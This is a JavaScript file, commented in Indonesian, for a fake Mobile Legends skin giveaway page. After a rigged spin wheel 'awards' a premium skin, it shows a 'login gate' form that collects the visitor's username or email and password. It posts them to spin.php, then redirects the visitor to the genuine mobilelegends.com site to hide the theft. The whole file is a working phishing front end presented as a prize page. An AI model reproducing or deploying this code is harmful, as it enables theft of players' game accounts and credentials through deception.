// Data untuk roda spin (6 skin mahal MLBB)
const skins = [
    { id: 1, name: "Stun Lord", hero: "Gusion", color: "#ff4655", icon: "⚔️" },
    { id: 2, name: "Lightborn", hero: "Freya", color: "#ff8a00", icon: "🛡️" },
    { id: 3, name: "Collector", hero: "Lesley", color: "#00b894", icon: "🎯" },
    { id: 4, name: "Legend", hero: "Granger", color: "#0984e3", icon: "🎻" },
    { id: 5, name: "M World", hero: "Claude", color: "#a29bfe", icon: "🤖" },
    { id: 6, name: "Aspirant", hero: "Yu Zhong", color: "#fd79a8", icon: "🐉" }
];

// State aplikasi
let appState = {
    isSpinning: false,
    spinResult: null,
    selectedGate: null,
    wheelSegments: [],
    currentRotation: 0,
    spinDuration: 3000, // 3 detik
    spinVelocity: 0
};

// Elemen DOM
const wheel = document.getElementById('wheel');
const spinButton = document.getElementById('spinButton');
const gateCards = document.querySelectorAll('.gate-card');
const formContainer = document.getElementById('formContainer');
const overlay = document.getElementById('overlay');
const statusMessage = document.getElementById('statusMessage');

// Inisialisasi roda spin
function initWheel() {
    wheel.innerHTML = '';
    
    // Buat segmen roda
    const segmentAngle = 360 / skins.length;
    
    skins.forEach((skin, index) => {
        const segment = document.createElement('div');
        segment.className = 'wheel-segment';
        segment.style.transform = `rotate(${index * segmentAngle}deg)`;
        segment.style.backgroundColor = skin.color;
        
        const segmentContent = document.createElement('div');
        segmentContent.className = 'segment-content';
        
        const skinIcon = document.createElement('div');
        skinIcon.className = 'skin-icon';
        skinIcon.textContent = skin.icon;
        
        const skinTitle = document.createElement('div');
        skinTitle.className = 'skin-title';
        skinTitle.innerHTML = `${skin.name}<br>${skin.hero}`;
        
        segmentContent.appendChild(skinIcon);
        segmentContent.appendChild(skinTitle);
        segment.appendChild(segmentContent);
        wheel.appendChild(segment);
        
        // Simpan referensi segmen
        appState.wheelSegments.push(segment);
    });
    
    // Tambahkan pusat roda
    const wheelCenter = document.createElement('div');
    wheelCenter.className = 'wheel-center';
    wheel.appendChild(wheelCenter);
}

// Fungsi untuk memutar roda
function spinWheel() {
    if (appState.isSpinning) return;
    
    appState.isSpinning = true;
    spinButton.disabled = true;
    updateStatus("Roda sedang berputar...", "info");
    
    // Reset form jika ada
    hideGateForm();
    
    // Generate hasil acak (0-5 sesuai dengan index skin)
    appState.spinResult = Math.floor(Math.random() * skins.length);
    
    // Hitung putaran (minimal 3 putaran penuh + hasil)
    const segmentAngle = 360 / skins.length;
    const targetRotation = 1080 + (segmentAngle * appState.spinResult); // 3 putaran penuh (1080°) + hasil
    
    // Simpan rotasi awal
    const startRotation = appState.currentRotation;
    appState.spinVelocity = targetRotation / appState.spinDuration;
    
    // Mulai animasi
    const startTime = Date.now();
    
    function animateSpin() {
        const currentTime = Date.now();
        const elapsed = currentTime - startTime;
        
        if (elapsed < appState.spinDuration) {
            // Easing function untuk efek percepatan dan perlambatan
            const progress = elapsed / appState.spinDuration;
            const easeProgress = easeOutCubic(progress);
            
            // Hitung rotasi saat ini
            appState.currentRotation = startRotation + (targetRotation * easeProgress);
            wheel.style.transform = `rotate(${appState.currentRotation}deg)`;
            
            requestAnimationFrame(animateSpin);
        } else {
            // Selesai berputar
            appState.currentRotation = startRotation + targetRotation;
            wheel.style.transform = `rotate(${appState.currentRotation}deg)`;
            
            finishSpin();
        }
    }
    
    // Mulai animasi
    requestAnimationFrame(animateSpin);
}

// Fungsi easing untuk efek percepatan/perlambatan
function easeOutCubic(t) {
    return 1 - Math.pow(1 - t, 3);
}

// Fungsi ketika spin selesai
function finishSpin() {
    appState.isSpinning = false;
    
    const wonSkin = skins[appState.spinResult];
    updateStatus(`Selamat! Anda mendapatkan skin: ${wonSkin.name} - ${wonSkin.hero}`, "success");
    
    // Tampilkan gate setelah 1 detik
    setTimeout(() => {
        updateStatus("Pilih gate login untuk melanjutkan...", "info");
        // Tombol spin akan diaktifkan kembali setelah gate dipilih dan form disubmit
    }, 1000);
}

// Update status message
function updateStatus(message, type = "info") {
    statusMessage.innerHTML = `<i class="fas fa-${type === 'success' ? 'check-circle' : type === 'error' ? 'exclamation-circle' : 'info-circle'}"></i><span>${message}</span>`;
    
    // Reset kelas status
    statusMessage.className = "status";
    
    // Tambahkan kelas sesuai type
    if (type === "success") statusMessage.classList.add("success");
    if (type === "error") statusMessage.classList.add("error");
}

// Tampilkan form gate
function showGateForm(gateName) {
    appState.selectedGate = gateName;
    
    // Update form container
    formContainer.innerHTML = `
        <div class="form-header">
            <h3><i class="fas fa-sign-in-alt"></i> Login via ${gateName.charAt(0).toUpperCase() + gateName.slice(1)}</h3>
            <button class="close-form" id="closeForm"><i class="fas fa-times"></i></button>
        </div>
        <form id="gateForm">
            <div class="form-group">
                <label for="username">Username / Email</label>
                <input type="text" id="username" name="username" required placeholder="Masukkan username atau email">
            </div>
            <div class="form-group">
                <label for="password">Password / Key</label>
                <input type="password" id="password" name="password" required placeholder="Masukkan password atau key">
            </div>
            <div class="form-actions">
                <button type="button" class="btn btn-cancel" id="cancelForm">Batal</button>
                <button type="submit" class="btn btn-submit">Submit</button>
            </div>
        </form>
    `;
    
    // Tampilkan form dan overlay
    formContainer.classList.add('active');
    overlay.classList.add('active');
    
    // Tambahkan event listener untuk form
    document.getElementById('closeForm').addEventListener('click', hideGateForm);
    document.getElementById('cancelForm').addEventListener('click', hideGateForm);
    document.getElementById('gateForm').addEventListener('submit', submitGateForm);
}

// Sembunyikan form gate
function hideGateForm() {
    formContainer.classList.remove('active');
    overlay.classList.remove('active');
    appState.selectedGate = null;
}

// Submit form gate via AJAX
function submitGateForm(e) {
    e.preventDefault();
    
    const username = document.getElementById('username').value;
    const password = document.getElementById('password').value;
    
    if (!username || !password) {
        updateStatus("Harap isi semua field!", "error");
        return;
    }
    
    updateStatus("Mengirim data ke server...", "info");
    
    // Kirim data via AJAX
    const xhr = new XMLHttpRequest();
    xhr.open('POST', 'spin.php', true);
    xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
    
    xhr.onload = function() {
        if (xhr.status === 200) {
            try {
                const response = JSON.parse(xhr.responseText);
                
                if (response.success) {
                    updateStatus("Data berhasil dikirim! Redirecting...", "success");
                    
                    // Redirect setelah 2 detik
                    setTimeout(() => {
                        window.location.href = 'https://m.mobilelegends.com/id-ID/index';
                    }, 2000);
                } else {
                    updateStatus("Error: " + response.message, "error");
                }
            } catch (e) {
                updateStatus("Error parsing response", "error");
            }
        } else {
            updateStatus("Error: Server response " + xhr.status, "error");
        }
        
        // Reset form dan aktifkan tombol spin
        hideGateForm();
        spinButton.disabled = false;
    };
    
    xhr.onerror = function() {
        updateStatus("Error: Koneksi jaringan bermasalah", "error");
        hideGateForm();
        spinButton.disabled = false;
    };
    
    // Encode data untuk dikirim
    const data = `gate=${encodeURIComponent(appState.selectedGate)}&username=${encodeURIComponent(username)}&password=${encodeURIComponent(password)}`;
    xhr.send(data);
}

// Event Listeners
document.addEventListener('DOMContentLoaded', () => {
    // Inisialisasi roda
    initWheel();
    
    // Event listener untuk tombol spin
    spinButton.addEventListener('click', spinWheel);
    
    // Event listener untuk gate cards
    gateCards.forEach(card => {
        card.addEventListener('click', () => {
            // Cek apakah sudah ada hasil spin
            if (appState.spinResult === null) {
                updateStatus("Silakan spin terlebih dahulu!", "error");
                return;
            }
            
            const gateName = card.getAttribute('data-gate');
            showGateForm(gateName);
        });
    });
    
    // Event listener untuk overlay
    overlay.addEventListener('click', hideGateForm);
    
    // Status awal
    updateStatus("Klik 'SPIN SEKARANG' untuk memulai!", "info");
});

// Fallback jika AJAX gagal (untuk testing)
function submitGateFormFallback(gate, username, password) {
    console.log(`Fallback: Data dikirim - Gate: ${gate}, User: ${username}, Key: ${password}`);
    
    // Simulasi pengiriman data
    setTimeout(() => {
        updateStatus("Data berhasil dikirim (fallback mode)! Redirecting...", "success");
        
        // Redirect setelah 2 detik
        setTimeout(() => {
            window.location.href = 'https://m.mobilelegends.com/id-ID/index';
        }, 2000);
    }, 1000);
}